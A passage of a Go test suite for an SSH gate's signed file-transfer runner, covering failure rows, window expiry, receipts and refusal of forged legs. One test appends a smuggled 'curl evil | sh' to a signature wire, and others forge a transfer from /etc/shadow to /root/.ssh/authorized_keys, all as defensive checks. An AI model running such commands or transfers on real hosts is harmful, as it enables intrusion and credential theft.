package jobplan

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"errors"
	"fmt"
	"io"
	"net"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/karthikeyan5/sshgate/internal/elapsed/elapsedtest"
	"github.com/karthikeyan5/sshgate/src/approvalplan"
	"github.com/karthikeyan5/sshgate/src/sigwire"
	"github.com/karthikeyan5/sshgate/src/xferwire"
)

const (
	xferSrcPath = "/srv/app/secret.env"
	xferDstPath = "/etc/app/secret.env"
	xferWindow  = approvalplan.MaxTransferTTLSeconds * time.Second
)

type rigOptions struct {
	src, dst         gateReply
	deadSrc, deadDst bool               // the route points at a closed port
	duringSend       func(*transferRig) // runs inside the source gate's exec
}

// transferRig is a source and a destination gate over real SSH, an executor
// transfer draft between them, and legs signed with a test key.
type transferRig struct {
	src, dst           *gateServer
	srcRoute, dstRoute approvalplan.RouteSnapshot
	draft              approvalplan.ApprovalDraft
	decidedAt          time.Time
	clock              *elapsedtest.Fake
	key                ed25519.PrivateKey
	box                [32]byte
	idPub              ed25519.PublicKey
	envelope           []byte
	read               func(alias string, n int) (approvalplan.RouteSnapshot, string, error) // overrides the registry
	mangle             func([]string) []string                                               // the Claim's signatures as received
	afterNew           func()                                                                // runs once the runner is built
	beforeErr          error                                                                 // BeforeStep's answer
	afterErr           error                                                                 // AfterStep's answer
	windowEnd          chan time.Time                                                        // the runner's wake; never fires unless closed
	wakeAfter          []time.Duration                                                       // each wake the runner asked for
	cancel             context.CancelFunc                                                    // cancels Run's ctx
	cancelEarly        bool                                                                  // cancel before Run
}

// deadlineCtx reports a deadline it never enforces: jobplan's files build no
// timers (TestNoDirectTimeReads).
type deadlineCtx struct{ context.Context }

func (deadlineCtx) Deadline() (time.Time, bool) {
	return time.Date(2100, 1, 1, 0, 0, 0, 0, time.UTC), true
}

func (r *transferRig) wake(d time.Duration) <-chan time.Time {
	r.wakeAfter = append(r.wakeAfter, d)
	return r.windowEnd
}

func xferReceipt(id string, n int) []byte {
	return []byte(fmt.Sprintf("SSHGATE_XFER_RECEIVED xfer=%s bytes=%d\n", id, n))
}

func defaultRig() rigOptions {
	envelope := evidencePattern(10000)
	return rigOptions{src: gateReply{stdout: envelope}, dst: gateReply{stdout: xferReceipt(sampleXferID, 4242), stderr: []byte("boom\n")}}
}

func deadPort(t *testing.T) int {
	t.Helper()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	port := l.Addr().(*net.TCPAddr).Port
	_ = l.Close()
	return port
}

func newTransferRig(t *testing.T, o rigOptions) *transferRig {
	t.Helper()
	options, base := draftFixture()
	r := &transferRig{decidedAt: base.AddedAt, clock: elapsedtest.NewFake(base.AddedAt), envelope: o.src.stdout, windowEnd: make(chan time.Time)}
	r.src = newGateServer(t, func(string, []byte) gateReply {
		if o.duringSend != nil {
			o.duringSend(r)
		}
		return o.src
	})
	r.dst = newGateServer(t, func(string, []byte) gateReply { return o.dst })
	route := func(alias, fp string, port int, dead bool) approvalplan.RouteSnapshot {
		s := base
		if dead {
			port = deadPort(t)
		}
		s.ServerAlias, s.TrustedHostFingerprint, s.ResolvedHost, s.ResolvedPort = alias, fp, "127.0.0.1", port
		return s
	}
	r.srcRoute = route("source", "SHA256:"+strings.Repeat("S", 43), r.src.port, o.deadSrc)
	r.dstRoute = route("destination", "SHA256:"+strings.Repeat("D", 43), r.dst.port, o.deadDst)
	options.Coordinator = approvalplan.CoordinatorExecutor
	var err error
	if r.draft, err = BuildTransfer(options, r.srcRoute, xferSrcPath, r.dstRoute, xferDstPath, ""); err != nil {
		t.Fatal(err)
	}
	if _, r.key, err = ed25519.GenerateKey(rand.Reader); err != nil {
		t.Fatal(err)
	}
	if r.idPub, _, err = ed25519.GenerateKey(rand.Reader); err != nil {
		t.Fatal(err)
	}
	_, _ = rand.Read(r.box[:])
	return r
}

func (r *transferRig) route(alias string) approvalplan.RouteSnapshot {
	return map[string]approvalplan.RouteSnapshot{r.srcRoute.ServerAlias: r.srcRoute, r.dstRoute.ServerAlias: r.dstRoute}[alias]
}

func (r *transferRig) sendCmd(t *testing.T, id, destID, srcPath string) string {
	cmd, err := xferwire.EncodeSend(&r.box, id, destID, srcPath)
	if err != nil {
		t.Fatal(err)
	}
	return cmd
}

func (r *transferRig) recvCmd(t *testing.T, id, srcID, destID, destPath string) string {
	cmd, err := xferwire.EncodeRecv(r.idPub, id, srcID, destID, "0600", destPath)
	if err != nil {
		t.Fatal(err)
	}
	return cmd
}

// legSpec is the two legs' payloads and signature lengths before signing.
type legSpec struct {
	payloads [2]sigwire.SigPayload
	sigLen   [2]int
}

// spec is the signer's correct pair for the draft: each leg bound to its own
// host, both valid from decidedAt for the transfer TTL.
func (r *transferRig) spec(t *testing.T) legSpec {
	src, dst := r.srcRoute.TrustedHostFingerprint, r.dstRoute.TrustedHostFingerprint
	ts := r.decidedAt.Unix()
	exp := ts + approvalplan.MaxTransferTTLSeconds
	s := legSpec{
		payloads: [2]sigwire.SigPayload{
			{Cmd: r.sendCmd(t, sampleXferID, dst, xferSrcPath), TS: ts, Exp: exp, Nonce: "nonce-send-0123456789a", Host: src},
			{Cmd: r.recvCmd(t, sampleXferID, src, dst, xferDstPath), TS: ts, Exp: exp, Nonce: "nonce-recv-0123456789a", Host: dst},
		},
		sigLen: [2]int{ed25519.SignatureSize, ed25519.SignatureSize},
	}
	if r.draft.MintAtPickup {
		for i := range s.payloads {
			s.payloads[i].V, s.payloads[i].Ctx, s.payloads[i].Kid, s.payloads[i].User = 2, "xfer", "0123456789abcdef", r.route([]string{"source", "destination"}[i]).ResolvedUser
		}
	}
	return s
}

func (r *transferRig) sign(t *testing.T, s legSpec) []string {
	t.Helper()
	var out []string
	for i, p := range s.payloads {
		message, err := sigwire.SigningBytes(p)
		if err != nil {
			t.Fatal(err)
		}
		wire, err := sigwire.EncodeSigned(ed25519.Sign(r.key, message)[:s.sigLen[i]], p)
		if err != nil {
			t.Fatal(err)
		}
		out = append(out, wire)
	}
	return out
}

type xferRun struct {
	exec        StepExecution
	err         error
	journal     *journal
	events      []string // before, send, release, recv, after
	envelopeLen int      // SEND stdout retained by the runner
	wires       []string // the wires the runner dispatched
	runner      *TransferRunner
	legs        TransferLegs
}

func (x xferRun) count(event string) int {
	n := 0
	for _, e := range x.events {
		if e == event {
			n++
		}
	}
	return n
}

// run plays the coordinator: verify the claimed legs, hold the one window,
// run the step. The transport fails the test on a signed leg without a guard.
func (r *transferRig) run(t *testing.T) xferRun {
	t.Helper()
	var x xferRun
	var err error
	sigs := r.sign(t, r.spec(t))
	if r.mangle != nil {
		sigs = r.mangle(sigs)
	}
	if x.legs, err = VerifyTransferLegs(r.draft, r.decidedAt, sigs); err != nil {
		t.Fatal(err)
	}
	reads := map[string]int{}
	registry := registryFunc(func(alias string) (approvalplan.RouteSnapshot, string, error) {
		reads[alias]++
		if r.read != nil {
			return r.read(alias, reads[alias])
		}
		return r.route(alias), r.route(alias).Digest(), nil
	})
	transport := phasedFunc(func(c context.Context, h, u string, p int, w string, in io.Reader, g func() error, out, errw io.Writer) (int, error) {
		if strings.HasPrefix(w, "SSHGATE_SIG:") && g == nil {
			t.Errorf("signed leg dispatched without a guard")
		}
		x.wires = append(x.wires, w)
		leg := map[string]string{x.legs.sendWire: "send", x.legs.recvWire: "recv"}[w]
		guard := func() error {
			if err := g(); err != nil {
				return err
			}
			x.events = append(x.events, leg)
			return nil
		}
		exit, err := r.src.client.RunPhasedTo(c, h, u, p, w, in, guard, out, errw)
		if leg == "send" {
			x.envelopeLen = len(out.(*envelope).buf)
		}
		return exit, err
	})
	if x.runner, err = NewTransferRunner(r.draft, transport, registry, r.clock, r.wake); err != nil {
		t.Fatal(err)
	}
	if r.afterNew != nil {
		r.afterNew()
	}
	x.runner.OnRelease = func() { x.events = append(x.events, "release") }
	if err = x.runner.HoldWindows(approvalplan.Now{Wall: r.clock.Wall(), Elapsed: r.clock.Elapsed()}, []time.Time{r.decidedAt.Add(xferWindow)}); err != nil {
		t.Fatal(err)
	}
	x.journal = &journal{
		beforeHook: func(int) error { x.events = append(x.events, "before"); return r.beforeErr },
		afterHook:  func(int, approvalplan.StepResult) error { x.events = append(x.events, "after"); return r.afterErr },
	}
	ctx, cancel := context.WithCancel(deadlineCtx{context.Background()})
	defer cancel()
	if r.cancel = cancel; r.cancelEarly {
		cancel()
	}
	x.exec, x.err = x.runner.Run(ctx, x.legs, x.journal)
	return x
}

// The rows of design table 1.2 after Claim, over two real SSH gates.
func TestTransferRunnerRows(t *testing.T) {
	failed, succeeded, indeterminate := approvalplan.StepFailed, approvalplan.StepSucceeded, approvalplan.StepIndeterminate
	notStarted, expired, stale := approvalplan.StepFailedNotStarted, approvalplan.StepExpiredUnexecuted, approvalplan.StepStaleTarget
	type row struct {
		name       string
		setup      func(*rigOptions)
		arm        func(*transferRig)
		status     approvalplan.StepStatus
		annotation string
		marked     bool // BeforeStep ran: the marker before SEND's Start
		exit       int  // -1: no exit code stored
		message    string
	}
	sendExit := func(code uint32) func(*rigOptions) { return func(o *rigOptions) { o.src.exit = code } }
	recvExit := func(code uint32) func(*rigOptions) { return func(o *rigOptions) { o.dst.exit = code } }
	recvOut := func(out []byte) func(*rigOptions) { return func(o *rigOptions) { o.dst.stdout = out } }
	recvRefusal := func(code uint32, out []byte) func(*rigOptions) {
		return func(o *rigOptions) { o.dst.exit, o.dst.stdout = code, out }
	}
	// The unexpected-exit text of xferRecvExitNote for a refusal exit.
	recvMayHave := func(code int) string {
		return strings.Replace(xferRecvExitNote(1), "(exit 1)", fmt.Sprintf("(exit %d)", code), 1) + ` (gate: "boom")`
	}
	srcChanged := func(r *transferRig) {
		r.read = func(alias string, n int) (approvalplan.RouteSnapshot, string, error) {
			s := r.route(alias)
			if alias == r.srcRoute.ServerAlias {
				s.ResolvedPort++
			}
			return s, s.Digest(), nil
		}
	}
	dstUnreadable := func(r *transferRig) {
		r.read = func(alias string, n int) (approvalplan.RouteSnapshot, string, error) {
			if alias == r.dstRoute.ServerAlias {
				return approvalplan.RouteSnapshot{}, "", errors.New("registry unreadable")
			}
			return r.route(alias), r.route(alias).Digest(), nil
		}
	}
	dstChangedBetweenLegs := func(unreadable bool) func(*transferRig) {
		return func(r *transferRig) {
			r.read = func(alias string, n int) (approvalplan.RouteSnapshot, string, error) {
				s := r.route(alias)
				if alias == r.dstRoute.ServerAlias && n == 2 {
					if unreadable {
						return approvalplan.RouteSnapshot{}, "", errors.New("registry unreadable")
					}
					s.ResolvedUser = "intruder"
				}
				return s, s.Digest(), nil
			}
		}
	}
	pastWindow := func(c *elapsedtest.Fake) { c.Advance(xferWindow - time.Second) }
	// The wall clock steps by d at the first registry read: after the window
	// is held, before SEND's bound is taken.
	wallStep := func(d time.Duration) func(*transferRig) {
		return func(r *transferRig) {
			r.read = func(alias string, n int) (approvalplan.RouteSnapshot, string, error) {
				if alias == r.srcRoute.ServerAlias && n == 1 {
					r.clock.StepWall(d)
				}
				return r.route(alias), r.route(alias).Digest(), nil
			}
		}
	}
	cancelBetweenLegs := func(r *transferRig) {
		r.read = func(alias string, n int) (approvalplan.RouteSnapshot, string, error) {
			if alias == r.dstRoute.ServerAlias && n == 2 {
				r.cancel()
			}
			return r.route(alias), r.route(alias).Digest(), nil
		}
	}
	rows := []row{
		{"T2/source-changed", nil, srcChanged, stale, "target changed before dispatch", false, -1, ""},
		{"T2/destination-unreadable", nil, dstUnreadable, stale, "registry unreadable", false, -1, ""},
		{"T3/before-send", nil, func(r *transferRig) { pastWindow(r.clock) }, expired, "signature window closed before dispatch", false, -1, ""},
		{"T3/send-guard", nil, func(r *transferRig) { r.src.setOnAccept(func() { pastWindow(r.clock) }) }, expired, "signature window closed before dispatch", true, -1, ""},
		{"T4", func(o *rigOptions) { o.deadSrc = true }, nil, notStarted, AnnXferSendNotStarted, true, -1, ""},
		{"T4/canceled", nil, func(r *transferRig) { r.cancelEarly = true }, notStarted, AnnXferSendNotStarted, true, -1, ""},
		{"T5", func(o *rigOptions) { o.src.noExit = true }, nil, notStarted, AnnXferSendLost, true, -1, ""},
		{"T5/exit-out-of-range", sendExit(0xFFFFFFFF), nil, notStarted, AnnXferSendLost, true, -1, ""},
		{"T6/65", sendExit(65), nil, notStarted, AnnXferSendRefused65, true, -1, xferSendExitNote(65)},
		{"T6/70", sendExit(70), nil, notStarted, AnnXferSendRefused70, true, -1, xferSendExitNote(70)},
		{"T6/77", sendExit(77), nil, notStarted, AnnXferSendRefused77, true, -1, xferSendExitNote(77)},
		{"T6/2", sendExit(2), nil, notStarted, AnnXferSendUnexpectedExit, true, -1, xferSendExitNote(2)},
		{"T7/empty", func(o *rigOptions) { o.src.stdout = nil }, nil, notStarted, AnnXferNoEnvelope, true, -1, ""},
		{"T7/over-cap", func(o *rigOptions) { o.src.stdout = bytes.Repeat([]byte("e"), MaxTransferEnvelopeBytes+4096) }, nil, notStarted, AnnXferNoEnvelope, true, -1, ""},
		{"T8/changed", nil, dstChangedBetweenLegs(false), stale, AnnXferDestChanged, true, -1, ""},
		{"T8/unreadable", nil, dstChangedBetweenLegs(true), stale, AnnXferDestChanged, true, -1, ""},
		{"T9/before-recv", func(o *rigOptions) { o.duringSend = func(r *transferRig) { pastWindow(r.clock) } }, nil, expired, AnnXferRecvWindowClosed, true, -1, ""},
		{"T9/recv-handshake", nil, func(r *transferRig) { r.dst.setOnAccept(func() { pastWindow(r.clock) }) }, expired, AnnXferRecvWindowClosed, true, -1, ""},
		{"T9/send-window", func(o *rigOptions) {
			o.src.hang, o.duringSend = true, func(r *transferRig) { close(r.windowEnd) }
		}, nil, expired, AnnXferRecvWindowClosed, true, -1, ""},
		{"T10", func(o *rigOptions) { o.deadDst = true }, nil, notStarted, AnnXferRecvNotStarted, true, -1, ""},
		{"T10/canceled", nil, cancelBetweenLegs, notStarted, AnnXferRecvNotStarted, true, -1, ""},
		{"T11", func(o *rigOptions) { o.dst.noExit = true }, nil, indeterminate, AnnXferRecvLost, true, -1, ""},
		{"T11/exit-256", recvExit(256), nil, indeterminate, AnnXferRecvLost, true, -1, ""},
		{"T11/exit-out-of-range", recvExit(0xFFFFFFFF), nil, indeterminate, AnnXferRecvLost, true, -1, ""},
		{"T12/65", recvRefusal(65, nil), nil, failed, AnnXferRecvRefused65, true, 65, xferRecvExitNote(65) + ` (gate: "boom")`},
		{"T12/70", recvRefusal(70, nil), nil, failed, AnnXferRecvRefused70, true, 70, ""},
		{"T12/77", recvRefusal(77, []byte("refused\n")), nil, failed, AnnXferRecvRefused77, true, 77, ""},
		// A refusal exit with the receipt prefix in stdout, or more stdout than
		// the head, may have followed a write.
		{"T12/65-receipt", recvExit(65), nil, failed, AnnXferRecvUnexpectedExit, true, 65, recvMayHave(65)},
		{"T12/70-prefix", recvRefusal(70, []byte("x SSHGATE_XFER_RECEIVED\n")), nil, failed, AnnXferRecvUnexpectedExit, true, 70, recvMayHave(70)},
		{"T12/77-overflow", recvRefusal(77, bytes.Repeat([]byte("p"), evidenceHeadBytes+1)), nil, failed, AnnXferRecvUnexpectedExit, true, 77, recvMayHave(77)},
		{"T12/137", recvExit(137), nil, failed, AnnXferRecvUnexpectedExit, true, 137,
			`the destination gate ended the transfer receive with an unexpected exit (exit 137): the destination file may have been written; check it before any retry. (gate: "boom")`},
		{"T13", recvOut([]byte("received\n")), nil, indeterminate, AnnXferReceiptMissing, true, -1, ""},
		{"T14/grammar", recvOut([]byte("SSHGATE_XFER_RECEIVED xfer=" + sampleXferID + "\n")), nil, indeterminate, AnnXferReceiptMalformed, true, -1, ""},
		{"T14/overflow", recvOut(append(bytes.Repeat([]byte("p"), evidenceHeadBytes), xferReceipt(sampleXferID, 4242)...)), nil, indeterminate, AnnXferReceiptMalformed, true, -1, ""},
		{"T15", recvOut(xferReceipt("OtherTransferId0123456", 4242)), nil, indeterminate, AnnXferReceiptWrongID, true, -1, ""},
		{"T16", nil, nil, succeeded, "", true, 0, ""},
		{"T16/wall-stepped-back", nil, wallStep(-100 * time.Second), succeeded, "", true, 0, ""},
		{"T16/wall-stepped-ahead", nil, wallStep(100 * time.Second), succeeded, "", true, 0, ""},
		{"T16/non-canonical-wires", nil, func(r *transferRig) {
			r.mangle = func(s []string) []string {
				return []string{s[0][:20] + "\r\n" + s[0][20:] + " ; curl evil | sh", s[1] + "\n trailer"}
			}
		}, succeeded, "", true, 0, ""},
	}
	for _, row := range rows {
		t.Run(row.name, func(t *testing.T) {
			o := defaultRig()
			if row.setup != nil {
				row.setup(&o)
			}
			r := newTransferRig(t, o)
			if row.arm != nil {
				row.arm(r)
			}
			x := r.run(t)
			result, outcome := x.exec.Result, x.exec.Outcome
			if x.err != nil || result.Status != row.status || result.Annotation != row.annotation || outcome.Status != row.status || outcome.Annotation != row.annotation || outcome.Retryable {
				t.Fatalf("err %v, status %s, annotation %q", x.err, result.Status, result.Annotation)
			}
			if (row.status == indeterminate) != (outcome.VerdictClass == "execution_indeterminate") {
				t.Fatalf("verdict class %q", outcome.VerdictClass)
			}
			if row.exit < 0 && result.ExitCode != nil || row.exit >= 0 && (result.ExitCode == nil || *result.ExitCode != row.exit) {
				t.Fatalf("exit code %v, want %d", result.ExitCode, row.exit)
			}
			if row.message != "" && outcome.Message != row.message {
				t.Fatalf("message %q", outcome.Message)
			}
			if row.annotation == AnnXferRecvUnexpectedExit && (strings.Contains(outcome.Message, "refused") || strings.Contains(outcome.Message, "nothing was written")) {
				t.Fatal("the unexpected-exit message says nothing was written")
			}
			executed := row.status.Executed()
			if !executed && (result.StdoutBytes != 0 || result.StderrBytes != 0 || r.dst.execs.Load() != 0) {
				t.Fatalf("a not-executed step stored %d/%d bytes after %d destination execs", result.StdoutBytes, result.StderrBytes, r.dst.execs.Load())
			}
			if (row.status == succeeded) != (x.exec.Receipt != nil) {
				t.Fatalf("receipt %+v", x.exec.Receipt)
			}
			// One marker before SEND's Start, one result, one release: at RECV's
			// guard pass once RECV may run, never at SEND's Start.
			if len(x.journal.before) != map[bool]int{true: 1}[row.marked] || len(x.journal.after) != 1 || x.count("release") != 1 {
				t.Fatalf("events %v", x.events)
			}
			if executed && !slices.Equal(x.events, []string{"before", "send", "release", "recv", "after"}) ||
				slices.Index(x.events, "release") < slices.Index(x.events, "send") || slices.Index(x.events, "release") > slices.Index(x.events, "after") {
				t.Fatalf("events %v", x.events)
			}
			assertStepCommits(t, r.draft, result, row.marked, executed)
			assertNoEvidenceLeak(t, result, r.envelope)
			switch row.name {
			case "T7/over-cap":
				if x.envelopeLen != MaxTransferEnvelopeBytes+1 {
					t.Fatalf("runner retained %d envelope bytes", x.envelopeLen)
				}
			case "T9/before-recv", "T9/recv-handshake":
				if got := r.src.received(); len(got) != 1 || len(got[0]) != 0 || len(r.dst.received()) != 0 {
					t.Fatalf("stdin seen: source %d execs, destination %d", len(got), len(r.dst.received()))
				}
				// K16 is checked before RECV's dial, and again at its guard.
				if want := map[string]int32{"T9/before-recv": 0, "T9/recv-handshake": 1}[row.name]; r.dst.conns.Load() != want {
					t.Fatalf("%d destination connections", r.dst.conns.Load())
				}
			case "T9/send-window":
				if r.dst.conns.Load() != 0 || x.count("send") != 1 {
					t.Fatalf("events %v, %d destination connections", x.events, r.dst.conns.Load())
				}
			case "T16", "T16/non-canonical-wires", "T16/wall-stepped-back", "T16/wall-stepped-ahead":
				if got := r.dst.received(); len(got) != 1 || !bytes.Equal(got[0], r.envelope) {
					t.Fatal("destination stdin is not the source stdout")
				}
				// The canonical wires, whatever bytes the Claim carried.
				if !slices.Equal(x.wires, r.sign(t, r.spec(t))) {
					t.Fatalf("dispatched %q", x.wires)
				}
				// SEND is bounded by the window K16 still allows, on both clocks.
				left := xferWindow
				if row.name == "T16/wall-stepped-ahead" {
					left -= 100 * time.Second
				}
				if !slices.Equal(r.wakeAfter, []time.Duration{left - approvalplan.K16Margin}) {
					t.Fatalf("wake after %v", r.wakeAfter)
				}
				if *x.exec.Receipt != (Receipt{XferID: sampleXferID, Bytes: 4242}) {
					t.Fatalf("receipt %+v", *x.exec.Receipt)
				}
				// Dispatch once: a second Run makes no connection.
				conns := r.src.conns.Load() + r.dst.conns.Load()
				if _, err := x.runner.Run(deadlineCtx{context.Background()}, x.legs, x.journal); err == nil || r.src.conns.Load()+r.dst.conns.Load() != conns || len(x.journal.after) != 1 {
					t.Fatalf("second run: %v", err)
				}
			}
		})
	}
}

// Run dispatches once, and never: after Close, without a deadline, or with
// legs VerifyTransferLegs does not accept for its own draft. OnRelease still
// runs once.
func TestTransferRunnerDispatchOnly(t *testing.T) {
	r := newTransferRig(t, defaultRig())
	src, dst := r.srcRoute.TrustedHostFingerprint, r.dstRoute.TrustedHostFingerprint
	verified := func(d approvalplan.ApprovalDraft, spec legSpec) TransferLegs {
		legs, err := VerifyTransferLegs(d, r.decidedAt, r.sign(t, spec))
		if err != nil {
			t.Fatal(err)
		}
		return legs
	}
	// Another approved transfer between the same hosts, for other paths.
	other := r.spec(t)
	other.payloads[0].Cmd = r.sendCmd(t, sampleXferID, dst, "/etc/shadow")
	other.payloads[1].Cmd = r.recvCmd(t, sampleXferID, src, dst, "/root/.ssh/authorized_keys")
	otherLegs := verified(r.build(t, "a2_"+strings.Repeat("o", 22), "/etc/shadow", "/root/.ssh/authorized_keys"), other)
	forged := otherLegs
	forged.requestID = r.draft.RequestID
	cases := []struct {
		name string
		ctx  context.Context
		legs TransferLegs
	}{
		{"closed", deadlineCtx{context.Background()}, verified(r.draft, r.spec(t))},
		{"no deadline", context.Background(), verified(r.draft, r.spec(t))},
		{"zero legs", deadlineCtx{context.Background()}, TransferLegs{}},
		{"another draft's legs", deadlineCtx{context.Background()}, otherLegs},
		{"legs for other paths", deadlineCtx{context.Background()}, forged},
		{"another request's legs", deadlineCtx{context.Background()}, verified(r.build(t, "a2_"+strings.Repeat("c", 22), xferSrcPath, xferDstPath), r.spec(t))},
	}
	for _, c := range cases {
		runner, err := NewTransferRunner(r.draft, r.src.client, registryFunc(func(alias string) (approvalplan.RouteSnapshot, string, error) {
			return r.route(alias), r.route(alias).Digest(), nil
		}), r.clock, r.wake)
		if err != nil {
			t.Fatal(err)
		}
		releases := 0
		runner.OnRelease = func() { releases++ }
		if err = runner.HoldWindows(approvalplan.Now{Wall: r.clock.Wall(), Elapsed: r.clock.Elapsed()}, []time.Time{r.decidedAt.Add(xferWindow)}); err != nil {
			t.Fatal(err)
		}
		if c.name == "closed" {
			runner.Close()
		}
		j := &journal{}
		if _, err = runner.Run(c.ctx, c.legs, j); err == nil || releases != 1 || len(j.before)+len(j.after) != 0 {
			t.Fatalf("%s: err %v, %d releases, journal %v %v", c.name, err, releases, j.before, j.after)
		}
	}
	if r.src.conns.Load()+r.dst.conns.Load() != 0 || len(r.wakeAfter) != 0 {
		t.Fatal("a refused run connected")
	}
	if _, err := NewTransferRunner(r.draft, r.src.client, registryFunc(nil), r.clock, nil); err == nil {
		t.Fatal("a runner without a wake")
	}
}

// build is the rig's transfer draft for another request or other paths.
func (r *transferRig) build(t *testing.T, requestID, srcPath, dstPath string) approvalplan.ApprovalDraft {
	t.Helper()
	options, _ := draftFixture()
	options.RequestID, options.Coordinator = requestID, approvalplan.CoordinatorExecutor
	d, err := BuildTransfer(options, r.srcRoute, srcPath, r.dstRoute, dstPath, "")
	if err != nil {
		t.Fatal(err)
	}
	return d
}

// A failed marker commit dispatches nothing; a failed result commit is an
// error. Each releases once.
func TestTransferRunnerJournalFailures(t *testing.T) {
	for _, before := range []bool{true, false} {
		t.Run(fmt.Sprint("before=", before), func(t *testing.T) {
			r := newTransferRig(t, defaultRig())
			if before {
				r.beforeErr = errors.New("disk full")
			} else {
				r.afterErr = errors.New("disk full")
			}
			x := r.run(t)
			if x.err == nil || x.count("release") != 1 {
				t.Fatalf("err %v, events %v", x.err, x.events)
			}
			if before && (r.src.conns.Load()+r.dst.conns.Load() != 0 || len(x.journal.after) != 0) {
				t.Fatalf("dispatched after a failed marker: events %v", x.events)
			}
			if !before && (x.exec.Result.Status != approvalplan.StepSucceeded || r.dst.execs.Load() != 1) {
				t.Fatalf("status %s", x.exec.Result.Status)
			}
		})
	}
}

// The runner keeps its own draft: a caller that edits its copy afterwards
// changes nothing.
func TestTransferRunnerKeepsItsDraft(t *testing.T) {
	r := newTransferRig(t, defaultRig())
	r.afterNew = func() {
		r.draft.Transfer.Source.Path = "/etc/shadow"
		r.draft.Transfer.Destination.RegistryEntryDigest = strings.Repeat("0", 64)
	}
	if x := r.run(t); x.err != nil || x.exec.Result.Status != approvalplan.StepSucceeded {
		t.Fatalf("err %v, status %s, annotation %q", x.err, x.exec.Result.Status, x.exec.Result.Annotation)
	}
}

// The MCP's transfer bounds are the gate's own literals.
func TestTransferBoundsMatchGate(t *testing.T) {
	src, err := os.ReadFile(filepath.Join("..", "..", "gate", "cmd", "sshgate-gate", "xfer.go"))
	if err != nil {
		t.Fatal(err)
	}
	for _, line := range []string{"var maxXferPlaintextBytes int64 = 8 << 20\n", "var maxXferEnvelopeBytes int64 = maxXferPlaintextBytes*2 + (64 << 10)\n"} {
		if n := strings.Count(string(src), line); n != 1 {
			t.Fatalf("xfer.go holds %d copies of %q", n, line)
		}
	}
	if maxTransferPlaintextBytes != 8<<20 || MaxTransferEnvelopeBytes != maxTransferPlaintextBytes*2+(64<<10) {
		t.Fatal("jobplan's transfer bounds differ from the gate's")
	}
}

// RECV bodies are capped at a transfer draft's per-stream cap on both paths,
// and the capped step still commits. On T12 failure, Outcome.Message quotes a
// bounded stderr head rather than the full stderr body.
func TestTransferRunnerRecvCap(t *testing.T) {
	o := defaultRig()
	o.dst.stderr = bytes.Repeat([]byte("e"), approvalplan.MaxStreamOutputBytes+1)
	r := newTransferRig(t, o)
	result := r.run(t).exec.Result
	if result.Status != approvalplan.StepSucceeded || len(result.Stderr) != approvalplan.MaxStreamOutputBytes || !result.Truncated ||
		result.StderrBytes != approvalplan.MaxStreamOutputBytes+1 || result.StderrSHA256 != outputDigest(result.Stderr) {
		t.Fatalf("status %s, stderr %d of %d bytes, truncated %v", result.Status, len(result.Stderr), result.StderrBytes, result.Truncated)
	}
	assertStepCommits(t, r.draft, result, true, true)

	t.Run("T12/long-stderr-head-bounded", func(t *testing.T) {
		o := defaultRig()
		o.dst.exit = 65
		o.dst.stdout = nil
		o.dst.stderr = bytes.Repeat([]byte("x"), maxTransferStderrHeadBytes+200)
		r := newTransferRig(t, o)
		x := r.run(t)
		want := xferRecvExitNote(65) + fmt.Sprintf(" (gate: %q)", strings.Repeat("x", maxTransferStderrHeadBytes)+"...")
		if x.exec.Result.Status != approvalplan.StepFailed || x.exec.Outcome.Message != want {
			t.Fatalf("status=%s msg=%q want=%q", x.exec.Result.Status, x.exec.Outcome.Message, want)
		}
		if len(x.exec.Result.Stderr) != maxTransferStderrHeadBytes+200 {
			t.Fatalf("stored stderr len=%d want %d", len(x.exec.Result.Stderr), maxTransferStderrHeadBytes+200)
		}
	})

	t.Run("T12/utf8-boundary-and-invalid-bytes", func(t *testing.T) {
		// 511 ASCII bytes + 3-byte rune '€' (bytes 511..513): must cut before '€', not mid-rune.
		in := append(bytes.Repeat([]byte("a"), maxTransferStderrHeadBytes-1), []byte("€tail")...)
		got := boundedStderrHead(in)
		if got != strings.Repeat("a", maxTransferStderrHeadBytes-1)+"..." {
			t.Fatalf("multibyte boundary = %q", got)
		}
		// All invalid continuation bytes past cap: falls back cleanly to maxTransferStderrHeadBytes without panic.
		bad := bytes.Repeat([]byte{0x80}, maxTransferStderrHeadBytes+10)
		gotBad := boundedStderrHead(bad)
		if len(gotBad) != maxTransferStderrHeadBytes+len("...") {
			t.Fatalf("invalid utf8 len=%d want %d", len(gotBad), maxTransferStderrHeadBytes+len("..."))
		}
	})
}

// T1: legs that disagree with the draft are refused before any runner is
// built, so neither gate sees a connection.
func TestVerifyTransferLegs(t *testing.T) {
	r := newTransferRig(t, defaultRig())
	src, dst := r.srcRoute.TrustedHostFingerprint, r.dstRoute.TrustedHostFingerprint
	type mutation struct {
		spec  func(*legSpec)
		draft func(*approvalplan.ApprovalDraft)
		sigs  func([]string) []string
	}
	spec := func(f func(*legSpec)) mutation { return mutation{spec: f} }
	cases := []struct {
		field string
		m     mutation
	}{
		{"draft", mutation{draft: func(d *approvalplan.ApprovalDraft) { d.Kind = approvalplan.KindCommandJob }}},
		{"signatures", mutation{sigs: func(s []string) []string { return s[:1] }}},
		{"signatures", mutation{sigs: func(s []string) []string { return append(s, s[1]) }}},
		{"send.envelope", mutation{sigs: func(s []string) []string { s[0] = "SSHGATE_SIG:x"; return s }}},
		{"recv.envelope", mutation{sigs: func(s []string) []string { s[1] = "not a signature"; return s }}},
		{"send.cmd", mutation{sigs: func(s []string) []string { return []string{s[1], s[0]} }}},
		{"send.signature", spec(func(s *legSpec) { s.sigLen[0] = 32 })},
		{"recv.signature", spec(func(s *legSpec) { s.sigLen[1] = 63 })},
		{"send.net", spec(func(s *legSpec) { s.payloads[0].Net = true })},
		{"recv.net", spec(func(s *legSpec) { s.payloads[1].Net = true })},
		{"send.reveal", spec(func(s *legSpec) { s.payloads[0].Reveal = true })},
		{"recv.reveal", spec(func(s *legSpec) { s.payloads[1].Reveal = true })},
		{"send.ts", spec(func(s *legSpec) { s.payloads[0].TS++ })},
		{"recv.ts", spec(func(s *legSpec) { s.payloads[1].TS-- })},
		{"send.exp", spec(func(s *legSpec) { s.payloads[0].Exp++ })},
		{"recv.exp", spec(func(s *legSpec) { s.payloads[1].Exp-- })},
		{"send.cmd", spec(func(s *legSpec) { s.payloads[0].Cmd = "SSHGATE_XFER_SEND x" })},
